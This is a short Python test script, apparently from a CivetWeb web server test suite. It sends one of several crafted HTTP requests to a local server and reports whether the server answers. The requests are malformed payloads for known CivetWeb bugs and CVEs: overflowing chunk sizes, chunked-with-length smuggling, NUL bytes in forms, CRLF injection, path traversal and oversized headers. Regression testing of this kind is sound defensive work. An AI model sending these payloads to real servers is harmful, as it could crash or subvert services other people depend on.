"""attack.py PORT NAME: send one crafted request, print "answered" / "no answer" (tests/civetweb/run.sh)."""
import socket
import sys

port, name = int(sys.argv[1]), sys.argv[2]
host = b"Host: 127.0.0.1:%d\r\n" % port
post = b"POST /form HTTP/1.1\r\n" + host


def form(body, kind=b"application/x-www-form-urlencoded", length=None):
    return post + b"Content-Type: %s\r\nContent-Length: %d\r\n\r\n" % (kind, len(body) if length is None else length) + body


requests = {
    "plain": b"GET /dir/ HTTP/1.1\r\n" + host + b"\r\n",
    # CVE-2025-55763: a folder without its slash, whose name grows when it is encoded, and a query
    "redirect": b"GET " + (b"/" + b"%20" * 250) * 12 + b"?" + b"A" * 4000 + b" HTTP/1.1\r\n" + host + b"\r\n",
    # CVE-2025-9648: a NUL byte in a form
    "form-nul": form(b"a=1\0&b=2&c\0=3"),
    # PR 1411: the part's body starts with the boundary
    "form-part": form(b"--BOUNDARY42\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\n--BOUNDARY42--\r\n", b"multipart/form-data; boundary=BOUNDARY42"),
    "game": b"GET /api?" + b"A" * 15000 + b" HTTP/1.1\r\n" + host + b"\r\n",
    "game-docs": b"GET /%2e%2e/?" + b"A" * 15000 + b" HTTP/1.1\r\n" + host + b"\r\n",
    # PR 1449 and 588860e30: chunk sizes that overflow; chunked together with a length
    "chunk-size": post + b"Transfer-Encoding: chunked\r\n\r\n1\r\na\r\nffffffffffffffff\r\n",
    "chunk-and-length": post + b"Transfer-Encoding: chunked\r\nContent-Length: 5\r\n\r\n0\r\n\r\n",
    # PR 1448: more headers than CivetWeb keeps
    "many-headers": b"GET / HTTP/1.1\r\n" + b"".join(b"X-%d: y\r\n" % i for i in range(80)) + host + b"\r\n",
    "crlf": b"GET /a%0d%0aX-Evil:1 HTTP/1.1\r\n" + host + b"\r\n",
}
s = socket.create_connection(("127.0.0.1", port), 5)
s.settimeout(8)
data = b""
try:
    s.sendall(requests[name])
    s.shutdown(socket.SHUT_WR)
    while True:
        k = s.recv(65536)
        if not k:
            break
        data += k
except OSError:
    pass
print("answered " + data.split(b"\r\n")[0].decode("latin-1") if data else "no answer")
